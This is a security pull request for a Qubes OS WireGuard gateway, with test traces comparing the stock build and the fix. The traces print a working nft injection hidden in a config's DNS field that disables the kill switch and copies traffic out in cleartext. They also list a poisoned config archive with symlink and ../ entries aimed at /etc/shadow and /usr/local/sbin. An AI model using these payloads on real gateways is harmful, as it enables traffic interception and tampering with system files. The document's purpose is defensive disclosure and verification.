Fixes the issues reported in #1. A crafted `DNS =` line in a `.conf` could add its own nft rules to the gateway, and on a live gateway that was enough to copy downstream traffic out of the uplink in cleartext. This PR validates every `.conf` field before it reaches the ruleset, flushes conntrack on `qvpn use`, refuses config archives with symlink, hardlink or `../` entries, loads the firewall before `eth0` comes up, adds forward/input filtering to `qmode=nat`, pins the SHA-256 of Tiny Core's `rootfs64.gz` in `build.sh`, and fixes `qvif`'s handling of XenStore states 7/8 and IPv6 `ip` values.

Tested end to end on bare-metal Qubes OS 4.3.2 (Xen 4.19.6, KSM off): stock `bbcbd6f` and this PR (`a4e4b88`) built with `build.sh` from the same Tiny Core 17.x rootfs, each booted as a PVH gateway with real WireGuard servers upstream and Fedora 44 qubes downstream.

| Check | stock `bbcbd6f` | this PR |
|---|---|---|
| Crafted `DNS =` line, 5 UDP packets from a downstream qube | loaded; 10 cleartext copies on the uplink | `invalid IPv4 DNS`, 0 cleartext frames |
| Long-lived DNS socket across `qvpn use srv2` | `after_switch: FROM_VPN_DNS_1` | `after_switch: FROM_VPN_DNS_2` |
| Config with `DNS` = `Endpoint` | accepted, DNS dead | refused, DNS keeps working |
| `qmode=nat`, one downstream qube pings another | 3/3 replies | 0/3 |

The decisive lines from the stock run (the uplink capture in the qube above the gateway):

```text
killsw : loaded
table inet qvpn
table ip cp
frames from the gateway MAC on the uplink during T1: 19; with SECRET payload in cleartext: 10
  #0053 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:38836 -> 10.99.9.9:9999 payload=b'SECRET-0-cleartext?'
```

and from this PR:

```text
qvpn: /run/vpn/wg/inj.conf: invalid IPv4 DNS '10.99.1.1;};};flushchaininetqvpnoutput;...'
frames from the gateway MAC on the uplink during T1: 5; with SECRET payload in cleartext: 0
```

Unchanged on both: DNS, TCP and UDP through the tunnel, 0 replies with `wg0` down, 0 IPv6 frames from the gateway, `make test` 48/48. One behaviour change to know about: a config tar with any bad entry is refused as a whole, so the gateway stays closed rather than loading the good configs in it (stock extracts the absolute symlink; busybox tar already skips the `..` entries). Not covered: a real VPN provider, the `qcwg-new.sh` dom0 flow, and `qvif` hotplug races (unit tests only).

Full record, scripts and raw logs: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/eff29ae596a2b640e65f7aab327a6566e72d04de/proofs/James333666999__qubes-core-wg__2/README.md

Full test traces (verbatim, qube names shortened):

<details><summary>stock bbcbd6f: crafted DNS= line (T1)</summary>

```text
##### VARIANT stock: initramfs sha256 513395a9641e1feb18420c769a14cbbbd1cc7aef852d0f742ede1c84f612862a
2026-12-12 20:35:13 UTC dom0 boot_id <scrubbed> KSM run = 0
xen-hypervisor-4.19.6-7.fc41.x86_64
qubes-core-dom0-4.3.53-1.fc41.noarch
kernel-qubes-vm-6.18.51-1.qubes.fc41.x86_64
kernel-qubes-vm-6.18.66-2.qubes.fc41.x86_64
xen_version            : 4.19.6
gateway kernel dir qcwg-stock: vmlinuz+modules.img hard links of /var/lib/qubes/vm-kernels/6.18.66-2.fc41; gateway MAC 00:16:3e:5e:6c:00

=== [stock] T1: crafted DNS= line (tabs + nft syntax: flush output chain, add a 'dup to 10.137.0.60 device eth0' table) ===
$ [gateway console] qvpn parse inj; qvpn use inj
address=10.99.0.2/32 dns=10.99.1.1;};};flush	chain	inet	qvpn	output;add	rule	inet	qvpn	output	accept;table	ip	cp{chain	cp{type	filter	hook	prerouting	priority	-300;iifname	"vif*"	dup	to	10.137.0.60	device	"eth0";};};table	inet	qvpn{chain	dns{ mtu=default endpoint=198.51.100.10 port=51820
qvpn: kill switch loaded for inj (endpoint 198.51.100.10:51820)
qvpn: tunnel up: inj (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]
$ [gateway console] qvpn status; nft list tables; nft list chain inet qvpn output | grep -c accept
config : inj   available: dnsep inj srv1 srv2 
tunnel : handshake 1s ago
xfer   : rx 92 tx 180 bytes
vifs   : vif356.0=10.137.0.62 
killsw : loaded
table inet qvpn
table ip cp
1
[exit 0]
$ [client] python3 probe.py secret   (UDP payload SECRET-n to 10.99.9.9:9999, should go only through wg0)
send SECRET-0 to 10.99.9.9:9999 -> UDP9999_OK
send SECRET-1 to 10.99.9.9:9999 -> UDP9999_OK
send SECRET-2 to 10.99.9.9:9999 -> UDP9999_OK
send SECRET-3 to 10.99.9.9:9999 -> UDP9999_OK
send SECRET-4 to 10.99.9.9:9999 -> UDP9999_OK
frames from the gateway MAC on the uplink during T1: 19; with SECRET payload in cleartext: 10
  #0053 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:38836 -> 10.99.9.9:9999 payload=b'SECRET-0-cleartext?'
  #0054 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:38836 -> 10.99.9.9:9999 payload=b'SECRET-0-cleartext?'
  #0056 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:35633 -> 10.99.9.9:9999 payload=b'SECRET-1-cleartext?'
  #0057 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:35633 -> 10.99.9.9:9999 payload=b'SECRET-1-cleartext?'
  #0059 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:40683 -> 10.99.9.9:9999 payload=b'SECRET-2-cleartext?'
  #0060 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:40683 -> 10.99.9.9:9999 payload=b'SECRET-2-cleartext?'
  #0062 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:52439 -> 10.99.9.9:9999 payload=b'SECRET-3-cleartext?'
  #0063 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:52439 -> 10.99.9.9:9999 payload=b'SECRET-3-cleartext?'
  #0065 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:43921 -> 10.99.9.9:9999 payload=b'SECRET-4-cleartext?'
  #0066 vif355.0 src=00:16:3e:5e:6c:00 IPv4 UDP 10.137.0.62:43921 -> 10.99.9.9:9999 payload=b'SECRET-4-cleartext?'
$ [gateway console] qvpn use srv1; nft list tables
qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
table ip cp
table inet qvpn
[exit 0]
```

</details>

<details><summary>stock bbcbd6f: DNS socket across qvpn use, DNS = Endpoint (T2, T3)</summary>

```text
=== [stock] T2: a long-lived DNS socket across 'qvpn use srv2' (srv1 DNS 10.99.1.1, srv2 DNS 10.99.2.1, same Address) ===
$ [gateway console] qvpn use srv2
qvpn: kill switch loaded for srv2 (endpoint 198.51.100.20:51821)
qvpn: tunnel up: srv2 (wg0 10.99.0.2 -> 198.51.100.20:51821), handshake ok
[exit 0]
$ [client] python3 probe.py switch   (fixed source port 45353 -> 10.139.1.1:53)
before_switch: FROM_VPN_DNS_1
after_switch: FROM_VPN_DNS_1
upstream responder hits for the switch test:
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:45353 b'pkt1-before-switch'
20:36:09 dst=10.99.1.1:53 src=10.99.0.2:45353 b'pkt2-after-switch'
$ [client] python3 probe.py dns   (new lookup after the switch)
getent ahostsv4 fresh-1797107770442483308.example -> ['10.99.9.9']
new socket UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_2
$ [gateway console] qvpn use srv1
qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]

=== [stock] T3: config whose DNS equals its Endpoint (dnsep: DNS = Endpoint = 198.51.100.10) ===
$ [gateway console] qvpn parse dnsep; qvpn use dnsep
address=10.99.0.2/32 dns=198.51.100.10 mtu=default endpoint=198.51.100.10 port=51820
qvpn: kill switch loaded for dnsep (endpoint 198.51.100.10:51820)
qvpn: tunnel up: dnsep (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]
$ [client] python3 probe.py dns
getent ahostsv4 fresh-1797107781020499771.example -> no answer within 15 s
new socket UDP 10.139.1.1:53 (raw) -> no reply (TimeoutError)
$ [gateway console] qvpn status
config : dnsep   available: dnsep inj srv1 srv2 
tunnel : handshake 19s ago
xfer   : rx 92 tx 180 bytes
vifs   : vif356.0=10.137.0.62 
killsw : loaded
[exit 0]
$ [gateway console] qvpn use srv1
qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]
$ [client] python3 probe.py dns   (back on srv1)
getent ahostsv4 fresh-1797107801361534684.example -> ['10.99.9.9']
new socket UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_1
```

</details>

<details><summary>stock bbcbd6f: boot, config tar check, normal use, kill switch, uplink capture, qmode=nat</summary>

```text
=== [stock] T4: config archive with symlink / hardlink / ../ entries (poison.tar) ===
drwx------ root/root         0 2023-11-14 22:13 wg/
-rw------- root/root         5 2023-11-14 22:13 wg/default
-rw------- root/root       299 2023-11-14 22:13 wg/srv1.conf
lrwxrwxrwx root/root         0 2023-11-14 22:13 wg/evil.conf -> /etc/shadow
lrwxrwxrwx root/root         0 2023-11-14 22:13 wg/sbin -> ../../usr/local/sbin
-rwxr-xr-x root/root        21 2023-11-14 22:13 wg/sbin/pwned-via-symlink
lrwxrwxrwx root/root         0 2023-11-14 22:13 wg/rel -> default
hrw------- root/root         0 2023-11-14 22:13 wg/hl.conf link to etc/inittab
tar: Removing leading `../../' from member names
-rwxr-xr-x root/root        21 2023-11-14 22:13 ../../usr/local/sbin/pwned-via-dotdot
$ qvm-volume import vpn-gw:private poison.tar; qvm-volume resize vpn-gw:private 16777216
$ qvm-start vpn-gw   (kernelopts: console=hvc0 rdinit=/sbin/init qip=10.137.0.61 qgw=10.137.0.60)
gateway boot log (qinit/qvpn lines):
  [2026-12-12 20:35:33] qinit: modules.img mounted (6.18.66-2.qubes.fc41.x86_64)
  [2026-12-12 20:35:33] qinit: uplink eth0 10.137.0.61 via 10.137.0.60
  [2026-12-12 20:35:33] qinit: downstream vifs will use address 10.137.0.61
  [2026-12-12 20:35:33] qvpn: kill switch loaded (nothing forwarded until a tunnel is up)
  [2026-12-12 20:35:33] qinit: ready - type 'qvpn' for status
  [2026-12-12 20:35:33] root@(none):~# qvpn: configs: evil srv1  - using 'srv1'
  [2026-12-12 20:35:33] qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
  [2026-12-12 20:35:33] qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
$ [gateway console] ls -la /run/vpn/wg 2>&1; ls -la /usr/local/sbin | grep -c pwned; ls /usr/local/sbin | grep pwned; qvpn status
total 8
drwx------    3 root     root           140 Dec 12 20:35 .[1;34m..[m
drwx------    4 root     root            80 Dec 12 20:35 .[1;34m...[m
-rw-------    1 root     root             5 Nov 14  2023 .[0;0mdefault.[m
lrwxrwxrwx    1 root     root            11 Dec 12 20:35 .[1;36mevil.conf.[m -> .[0;0m/etc/shadow.[m
lrwxrwxrwx    1 root     root             7 Dec 12 20:35 .[1;36mrel.[m -> .[0;0mdefault.[m
drwx------    2 root     root            60 Dec 12 20:35 .[1;34msbin.[m
-rw-------    1 root     root           299 Nov 14  2023 .[0;0msrv1.conf.[m
0
config : srv1   available: evil srv1 
tunnel : handshake 4s ago
xfer   : rx 220 tx 308 bytes
vifs   : 
killsw : loaded
[exit 0]

=== [stock] boot the gateway with the configs (srv1 default, srv2, inj, dnsep): mkvpn-all-stock.tar ===
$ qvm-volume import vpn-gw:private mkvpn-all-stock.tar; qvm-volume resize vpn-gw:private 16777216
$ qvm-start vpn-gw   (kernelopts: console=hvc0 rdinit=/sbin/init qip=10.137.0.61 qgw=10.137.0.60 qwg=srv1)
gateway boot log (qinit/qvpn lines):
  [2026-12-12 20:35:46] qinit: modules.img mounted (6.18.66-2.qubes.fc41.x86_64)
  [2026-12-12 20:35:46] qinit: uplink eth0 10.137.0.61 via 10.137.0.60
  [2026-12-12 20:35:46] qinit: downstream vifs will use address 10.137.0.61
  [2026-12-12 20:35:46] qvpn: kill switch loaded (nothing forwarded until a tunnel is up)
  [2026-12-12 20:35:46] qinit: ready - type 'qvpn' for status
  [2026-12-12 20:35:46] root@(none):~# qvpn: configs: dnsep inj srv1 srv2  - using 'srv1'
  [2026-12-12 20:35:46] qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
  [2026-12-12 20:35:46] qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
$ [gateway console] qvpn status
config : srv1   available: dnsep inj srv1 srv2 
tunnel : handshake 11s ago
xfer   : rx 220 tx 340 bytes
vifs   : vif356.0=10.137.0.62 
killsw : loaded
[exit 0]

=== [stock] R: normal use through the tunnel (DNS, TCP, UDP) ===
$ [client] python3 probe.py regress
getent ahostsv4 vpn-test.example -> ['10.99.9.9']
curl http://vpn-test.example:8080/ -> hello-through-the-tunnel
UDP 10.99.9.9:9999 -> UDP9999_OK
UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_1

=== [stock] K: kill switch, wg0 down ===
$ [gateway console] ifconfig wg0 down
[exit 0]
$ [client] python3 probe.py killsw
UDP 10.99.9.9:9999 -> no reply (TimeoutError)
UDP 10.139.1.1:53 -> no reply (TimeoutError)
UDP 198.51.100.10:9999 -> no reply (TimeoutError)
ping 10.99.9.9 -> 2 packets transmitted, 0 received, 100% packet loss, time 1041ms
replies_with_wg0_down=0
$ [gateway console] qvpn status
config : srv1   available: dnsep inj srv1 srv2 
tunnel : handshake 9s ago
xfer   : rx 220 tx 308 bytes
vifs   : vif356.0=10.137.0.62 
killsw : loaded
[exit 0]
$ [gateway console] qvpn use srv1
qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]

=== [stock] uplink capture (every frame the gateway MAC 00:16:3e:5e:6c:00 sent, outside T1) ===
frames from gateway: 74; IPv6: 0; non-ARP non-WireGuard: 10 (of which SECRET copies from T1: 10)
upstream responder log (all hits):
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:48055 dns-query
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:41579 dns-query
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:48055 dns-query
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:41579 dns-query
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:34688 dns-query
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:32896 dns-query
20:35:57 dst=10.99.9.9:9999 src=10.99.0.2:33385 b'regress-udp'
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:51536 b'regress-dns-raw'
--- switch test
20:35:57 dst=10.99.1.1:53 src=10.99.0.2:45353 b'pkt1-before-switch'
20:36:09 dst=10.99.1.1:53 src=10.99.0.2:45353 b'pkt2-after-switch'
20:36:10 dst=10.99.2.1:53 src=10.99.0.2:48898 dns-query
20:36:10 dst=10.99.2.1:53 src=10.99.0.2:43409 dns-query
20:36:10 dst=10.99.2.1:53 src=10.99.0.2:38676 b'fresh-dns-raw'
20:36:41 dst=10.99.1.1:53 src=10.99.0.2:53917 dns-query
20:36:41 dst=10.99.1.1:53 src=10.99.0.2:39687 dns-query
20:36:41 dst=10.99.1.1:53 src=10.99.0.2:53917 dns-query
20:36:41 dst=10.99.1.1:53 src=10.99.0.2:39687 dns-query
20:36:41 dst=10.99.1.1:53 src=10.99.0.2:57126 b'fresh-dns-raw'
20:36:41 dst=10.99.1.1:53 src=10.99.0.2:51765 dns-query
20:36:41 dst=10.99.1.1:53 src=10.99.0.2:56945 dns-query
20:36:43 dst=10.99.9.9:9999 src=10.99.0.2:38836 b'SECRET-0-cleartext?'
20:36:43 dst=10.99.9.9:9999 src=10.99.0.2:35633 b'SECRET-1-cleartext?'
20:36:43 dst=10.99.9.9:9999 src=10.99.0.2:40683 b'SECRET-2-cleartext?'
20:36:43 dst=10.99.9.9:9999 src=10.99.0.2:52439 b'SECRET-3-cleartext?'
20:36:43 dst=10.99.9.9:9999 src=10.99.0.2:43921 b'SECRET-4-cleartext?'

=== [stock] T5: qmode=nat (documented test mode): can one downstream qube reach another? ===
$ qvm-volume import vpn-gw:private good-stock.tar; qvm-volume resize vpn-gw:private 16777216
$ qvm-start vpn-gw   (kernelopts: console=hvc0 rdinit=/sbin/init qip=10.137.0.61 qgw=10.137.0.60 qmode=nat)
gateway boot log (qinit/qvpn lines):
  [2026-12-12 20:37:17] qinit: modules.img mounted (6.18.66-2.qubes.fc41.x86_64)
  [2026-12-12 20:37:17] qinit: uplink eth0 10.137.0.61 via 10.137.0.60
  [2026-12-12 20:37:17] qinit: downstream vifs will use address 10.137.0.61
  [2026-12-12 20:37:17] qinit: NAT-only mode (no VPN): masquerade out of eth0
  [2026-12-12 20:37:17] qinit: ready - type 'qvpn' for status
$ [gateway console] qvpn status; nft list tables
config : none   available: srv1 srv2 
tunnel : wg0 not created
vifs   : vif358.0=10.137.0.62 vif359.0=10.137.0.63 
killsw : MISSING
table ip qnat
[exit 0]
$ [client2] nft insert rule ip qubes input icmp type echo-request accept   (target qube answers pings)
accepted
$ [client2] ping 10.99.9.9   (second qube has network)
1 packets transmitted, 1 received, 0% packet loss, time 0ms
$ [client] ping 10.137.0.63
ping 10.137.0.63 (other downstream qube) -> 3 packets transmitted, 3 received, 0% packet loss, time 2041ms
$ [client] curl http://10.99.9.9:8080/   (NAT out of eth0, expected to work in this mode)
hello-through-the-tunnel
##### VARIANT stock DONE
```

</details>

<details><summary>PR #2 a4e4b88: crafted DNS= line (T1)</summary>

```text
##### VARIANT pr2: initramfs sha256 9fa43f04235e7c2d442eb48164f6bcd17439a16a6fc2fa131c3974e4edceda05
2026-12-12 20:38:18 UTC dom0 boot_id <scrubbed> KSM run = 0
xen-hypervisor-4.19.6-7.fc41.x86_64
qubes-core-dom0-4.3.53-1.fc41.noarch
kernel-qubes-vm-6.18.51-1.qubes.fc41.x86_64
kernel-qubes-vm-6.18.66-2.qubes.fc41.x86_64
xen_version            : 4.19.6
gateway kernel dir qcwg-pr2: vmlinuz+modules.img hard links of /var/lib/qubes/vm-kernels/6.18.66-2.fc41; gateway MAC 00:16:3e:5e:6c:00

=== [pr2] T1: crafted DNS= line (tabs + nft syntax: flush output chain, add a 'dup to 10.137.0.60 device eth0' table) ===
$ [gateway console] qvpn parse inj; qvpn use inj
qvpn: /run/vpn/wg/inj.conf: invalid IPv4 DNS '10.99.1.1;};};flushchaininetqvpnoutput;addruleinetqvpnoutputaccept;tableipcp{chaincp{typefilterhookpreroutingpriority-300;iifname"vif*"dupto10.137.0.60device"eth0";};};tableinetqvpn{chaindns{'
qvpn: /run/vpn/wg/inj.conf: invalid IPv4 DNS '10.99.1.1;};};flushchaininetqvpnoutput;addruleinetqvpnoutputaccept;tableipcp{chaincp{typefilterhookpreroutingpriority-300;iifname"vif*"dupto10.137.0.60device"eth0";};};tableinetqvpn{chaindns{'
[exit 1]
$ [gateway console] qvpn status; nft list tables; nft list chain inet qvpn output | grep -c accept
config : srv1   available: dnsep inj srv1 srv2 
tunnel : handshake 2s ago
xfer   : rx 556 tx 612 bytes
vifs   : vif362.0=10.137.0.62 
killsw : loaded
table inet qvpn
4
[exit 0]
$ [client] python3 probe.py secret   (UDP payload SECRET-n to 10.99.9.9:9999, should go only through wg0)
send SECRET-0 to 10.99.9.9:9999 -> UDP9999_OK
send SECRET-1 to 10.99.9.9:9999 -> UDP9999_OK
send SECRET-2 to 10.99.9.9:9999 -> UDP9999_OK
send SECRET-3 to 10.99.9.9:9999 -> UDP9999_OK
send SECRET-4 to 10.99.9.9:9999 -> UDP9999_OK
frames from the gateway MAC on the uplink during T1: 5; with SECRET payload in cleartext: 0
$ [gateway console] qvpn use srv1; nft list tables
qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
table inet qvpn
[exit 0]
```

</details>

<details><summary>PR #2 a4e4b88: DNS socket across qvpn use, DNS = Endpoint (T2, T3)</summary>

```text
=== [pr2] T2: a long-lived DNS socket across 'qvpn use srv2' (srv1 DNS 10.99.1.1, srv2 DNS 10.99.2.1, same Address) ===
$ [gateway console] qvpn use srv2
qvpn: kill switch loaded for srv2 (endpoint 198.51.100.20:51821)
qvpn: tunnel up: srv2 (wg0 10.99.0.2 -> 198.51.100.20:51821), handshake ok
[exit 0]
$ [client] python3 probe.py switch   (fixed source port 45353 -> 10.139.1.1:53)
before_switch: FROM_VPN_DNS_1
after_switch: FROM_VPN_DNS_2
upstream responder hits for the switch test:
20:38:50 dst=10.99.1.1:53 src=10.99.0.2:45353 b'pkt1-before-switch'
20:39:02 dst=10.99.2.1:53 src=10.99.0.2:45353 b'pkt2-after-switch'
$ [client] python3 probe.py dns   (new lookup after the switch)
getent ahostsv4 fresh-1797107942386907337.example -> ['10.99.9.9']
new socket UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_2
$ [gateway console] qvpn use srv1
qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]

=== [pr2] T3: config whose DNS equals its Endpoint (dnsep: DNS = Endpoint = 198.51.100.10) ===
$ [gateway console] qvpn parse dnsep; qvpn use dnsep
qvpn: /run/vpn/wg/dnsep.conf: DNS (198.51.100.10) cannot equal Endpoint (198.51.100.10)
qvpn: /run/vpn/wg/dnsep.conf: DNS (198.51.100.10) cannot equal Endpoint (198.51.100.10)
[exit 1]
$ [client] python3 probe.py dns
getent ahostsv4 fresh-1797107946969803047.example -> ['10.99.9.9']
new socket UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_1
$ [gateway console] qvpn status
config : srv1   available: dnsep inj srv1 srv2 
tunnel : handshake 5s ago
xfer   : rx 428 tx 612 bytes
vifs   : vif362.0=10.137.0.62 
killsw : loaded
[exit 0]
$ [gateway console] qvpn use srv1
qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]
$ [client] python3 probe.py dns   (back on srv1)
getent ahostsv4 fresh-1797107949366338202.example -> ['10.99.9.9']
new socket UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_1
```

</details>

<details><summary>PR #2 a4e4b88: boot, config tar check, normal use, kill switch, uplink capture, qmode=nat</summary>

```text
=== [pr2] T4: config archive with symlink / hardlink / ../ entries (poison.tar) ===
drwx------ root/root         0 2023-11-14 22:13 wg/
-rw------- root/root         5 2023-11-14 22:13 wg/default
-rw------- root/root       299 2023-11-14 22:13 wg/srv1.conf
lrwxrwxrwx root/root         0 2023-11-14 22:13 wg/evil.conf -> /etc/shadow
lrwxrwxrwx root/root         0 2023-11-14 22:13 wg/sbin -> ../../usr/local/sbin
-rwxr-xr-x root/root        21 2023-11-14 22:13 wg/sbin/pwned-via-symlink
lrwxrwxrwx root/root         0 2023-11-14 22:13 wg/rel -> default
hrw------- root/root         0 2023-11-14 22:13 wg/hl.conf link to etc/inittab
tar: Removing leading `../../' from member names
-rwxr-xr-x root/root        21 2023-11-14 22:13 ../../usr/local/sbin/pwned-via-dotdot
$ qvm-volume import vpn-gw:private poison.tar; qvm-volume resize vpn-gw:private 16777216
$ qvm-start vpn-gw   (kernelopts: console=hvc0 rdinit=/sbin/init qip=10.137.0.61 qgw=10.137.0.60)
gateway boot log (qinit/qvpn lines):
  [2026-12-12 20:38:25] qinit: modules.img mounted (6.18.66-2.qubes.fc41.x86_64)
  [2026-12-12 20:38:25] qvpn: kill switch loaded (nothing forwarded until a tunnel is up)
  [2026-12-12 20:38:25] qinit: downstream vifs will use address 10.137.0.61
  [2026-12-12 20:38:25] qinit: uplink eth0 10.137.0.61 via 10.137.0.60
  [2026-12-12 20:38:25] qinit: ready - type 'qvpn' for status
  [2026-12-12 20:38:25] root@(none):~# qvpn: refusing invalid or empty config archive on /dev/xvdb (32768 sectors)
  [2026-12-12 20:38:25] qvpn: no VPN configs found (import them with mkvpn.sh). Staying closed.
$ [gateway console] ls -la /run/vpn/wg 2>&1; ls -la /usr/local/sbin | grep -c pwned; ls /usr/local/sbin | grep pwned; qvpn status
ls: /run/vpn/wg: No such file or directory
0
qvpn: refusing invalid or empty config archive on /dev/xvdb (32768 sectors)
config : none   available: 
tunnel : wg0 not created
vifs   : 
killsw : loaded
[exit 0]

=== [pr2] boot the gateway with the configs (srv1 default, srv2, inj, dnsep): all-hand.tar ===
$ qvm-volume import vpn-gw:private all-hand.tar; qvm-volume resize vpn-gw:private 16777216
$ qvm-start vpn-gw   (kernelopts: console=hvc0 rdinit=/sbin/init qip=10.137.0.61 qgw=10.137.0.60 qwg=srv1)
gateway boot log (qinit/qvpn lines):
  [2026-12-12 20:38:38] qinit: modules.img mounted (6.18.66-2.qubes.fc41.x86_64)
  [2026-12-12 20:38:38] qvpn: kill switch loaded (nothing forwarded until a tunnel is up)
  [2026-12-12 20:38:38] qinit: downstream vifs will use address 10.137.0.61
  [2026-12-12 20:38:38] qinit: uplink eth0 10.137.0.61 via 10.137.0.60
  [2026-12-12 20:38:38] qinit: ready - type 'qvpn' for status
  [2026-12-12 20:38:38] root@(none):~# qvpn: configs: dnsep inj srv1 srv2  - using 'srv1'
  [2026-12-12 20:38:38] qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
  [2026-12-12 20:38:38] qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
$ [gateway console] qvpn status
config : srv1   available: dnsep inj srv1 srv2 
tunnel : handshake 11s ago
xfer   : rx 220 tx 340 bytes
vifs   : vif362.0=10.137.0.62 
killsw : loaded
[exit 0]

=== [pr2] R: normal use through the tunnel (DNS, TCP, UDP) ===
$ [client] python3 probe.py regress
getent ahostsv4 vpn-test.example -> ['10.99.9.9']
curl http://vpn-test.example:8080/ -> hello-through-the-tunnel
UDP 10.99.9.9:9999 -> UDP9999_OK
UDP 10.139.1.1:53 (raw) -> FROM_VPN_DNS_1

=== [pr2] K: kill switch, wg0 down ===
$ [gateway console] ifconfig wg0 down
[exit 0]
$ [client] python3 probe.py killsw
UDP 10.99.9.9:9999 -> no reply (TimeoutError)
UDP 10.139.1.1:53 -> no reply (TimeoutError)
UDP 198.51.100.10:9999 -> no reply (TimeoutError)
ping 10.99.9.9 -> 2 packets transmitted, 0 received, 100% packet loss, time 1031ms
replies_with_wg0_down=0
$ [gateway console] qvpn status
config : srv1   available: dnsep inj srv1 srv2 
tunnel : handshake 9s ago
xfer   : rx 220 tx 308 bytes
vifs   : vif362.0=10.137.0.62 
killsw : loaded
[exit 0]
$ [gateway console] qvpn use srv1
qvpn: kill switch loaded for srv1 (endpoint 198.51.100.10:51820)
qvpn: tunnel up: srv1 (wg0 10.99.0.2 -> 198.51.100.10:51820), handshake ok
[exit 0]

=== [pr2] uplink capture (every frame the gateway MAC 00:16:3e:5e:6c:00 sent, outside T1) ===
frames from gateway: 49; IPv6: 0; non-ARP non-WireGuard: 0 (of which SECRET copies from T1: 0)
upstream responder log (all hits):
20:38:49 dst=10.99.1.1:53 src=10.99.0.2:34045 dns-query
20:38:49 dst=10.99.1.1:53 src=10.99.0.2:38474 dns-query
20:38:49 dst=10.99.1.1:53 src=10.99.0.2:34045 dns-query
20:38:49 dst=10.99.1.1:53 src=10.99.0.2:38474 dns-query
20:38:49 dst=10.99.1.1:53 src=10.99.0.2:49502 dns-query
20:38:49 dst=10.99.1.1:53 src=10.99.0.2:59628 dns-query
20:38:49 dst=10.99.9.9:9999 src=10.99.0.2:52640 b'regress-udp'
20:38:49 dst=10.99.1.1:53 src=10.99.0.2:54261 b'regress-dns-raw'
--- switch test
20:38:50 dst=10.99.1.1:53 src=10.99.0.2:45353 b'pkt1-before-switch'
20:39:02 dst=10.99.2.1:53 src=10.99.0.2:45353 b'pkt2-after-switch'
20:39:02 dst=10.99.2.1:53 src=10.99.0.2:47363 dns-query
20:39:02 dst=10.99.2.1:53 src=10.99.0.2:33929 dns-query
20:39:02 dst=10.99.2.1:53 src=10.99.0.2:39400 b'fresh-dns-raw'
20:39:06 dst=10.99.1.1:53 src=10.99.0.2:43571 dns-query
20:39:06 dst=10.99.1.1:53 src=10.99.0.2:51140 dns-query
20:39:06 dst=10.99.1.1:53 src=10.99.0.2:44556 b'fresh-dns-raw'
20:39:09 dst=10.99.1.1:53 src=10.99.0.2:36759 dns-query
20:39:09 dst=10.99.1.1:53 src=10.99.0.2:59674 dns-query
20:39:09 dst=10.99.1.1:53 src=10.99.0.2:36827 b'fresh-dns-raw'
20:39:12 dst=10.99.9.9:9999 src=10.99.0.2:42883 b'SECRET-0-cleartext?'
20:39:12 dst=10.99.9.9:9999 src=10.99.0.2:45492 b'SECRET-1-cleartext?'
20:39:12 dst=10.99.9.9:9999 src=10.99.0.2:55518 b'SECRET-2-cleartext?'
20:39:12 dst=10.99.9.9:9999 src=10.99.0.2:34523 b'SECRET-3-cleartext?'
20:39:12 dst=10.99.9.9:9999 src=10.99.0.2:42813 b'SECRET-4-cleartext?'

=== [pr2] T5: qmode=nat (documented test mode): can one downstream qube reach another? ===
$ qvm-volume import vpn-gw:private good-pr2.tar; qvm-volume resize vpn-gw:private 16777216
